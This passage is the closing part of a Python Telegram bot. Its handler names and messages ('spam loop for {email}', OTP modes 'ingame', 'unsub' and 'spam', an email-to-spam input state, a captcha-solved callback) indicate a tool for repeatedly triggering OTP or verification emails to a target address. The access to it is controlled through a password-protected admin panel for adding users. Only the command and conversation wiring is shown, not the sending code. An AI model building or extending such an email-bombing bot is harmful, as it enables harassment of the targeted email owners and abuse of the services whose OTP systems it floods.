                    await app.bot.send_message(chat_id, f"♻️ Resumed spam loop for {email}")
                except Exception:
                    pass


def main() -> None:
    token = TELEGRAM_BOT_TOKEN.strip()
    if not token or token == "YOUR_TELEGRAM_BOT_TOKEN_HERE":
        raise RuntimeError("Set TELEGRAM_BOT_TOKEN at the top of the file or in the environment.")

    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)

    start_keepalive_server(PORT)

    app = Application.builder().token(token).post_init(on_startup).build()

    conv = ConversationHandler(
        entry_points=[
            CommandHandler("start", start_cmd),
            CommandHandler("admin", admin_cmd),
            CallbackQueryHandler(otp_select_mode, pattern=r"^otp:(ingame|unsub|spam)$"),
            CallbackQueryHandler(admin_auth_prompt_callback, pattern=r"^admin:auth_prompt$"),
            CallbackQueryHandler(
                admin_callback_router,
                pattern=r"^admin:(open|stats|main_menu|add_user|del_one|del_all)$",
            ),
        ],
        states={
            OTP_MODE_STATE: [
                CallbackQueryHandler(otp_select_mode, pattern=r"^otp:(ingame|unsub|spam)$"),
                CallbackQueryHandler(admin_auth_prompt_callback, pattern=r"^admin:auth_prompt$"),
            ],
            OTP_EMAIL_STATE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, otp_receive_email_and_run),
            ],
            OTP_SPAM_EMAIL_STATE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, spam_receive_email),
            ],
            ADMIN_PANEL_PASS_STATE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, admin_verify_panel_password),
            ],
            ADMIN_USER_ID_STATE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, admin_receive_user_id),
            ],
            ADMIN_ADD_PASS_STATE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, admin_receive_add_password),
            ],
            ADMIN_CONFIRM_NEW_STATE: [
                CallbackQueryHandler(admin_confirm_new, pattern=r"^admin:(confirm_new|open)$"),
            ],
            ADMIN_CHAT_ID_STATE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, admin_receive_chat_id),
            ],
            ADMIN_DELETE_ONE_STATE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, admin_delete_one_user),
            ],
            ADMIN_DELETE_ALL_CONFIRM_STATE: [
                CallbackQueryHandler(admin_delete_all_confirm, pattern=r"^admin:(del_all_yes|open)$"),
            ],
        },
        fallbacks=[
            CommandHandler("start", start_cmd),
            CommandHandler("admin", admin_cmd),
            CommandHandler("stop", stop_cmd),
            CommandHandler("status", status_cmd),
        ],
        per_message=False,
        allow_reentry=True,
    )

    app.add_handler(conv)
    app.add_handler(CommandHandler("stop", stop_cmd))
    app.add_handler(CommandHandler("status", status_cmd))
    app.add_handler(CallbackQueryHandler(captcha_solved_callback, pattern=r"^captcha:solved$"))
    app.add_handler(MessageHandler(filters.ALL, unauthorized_message_guard))

    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
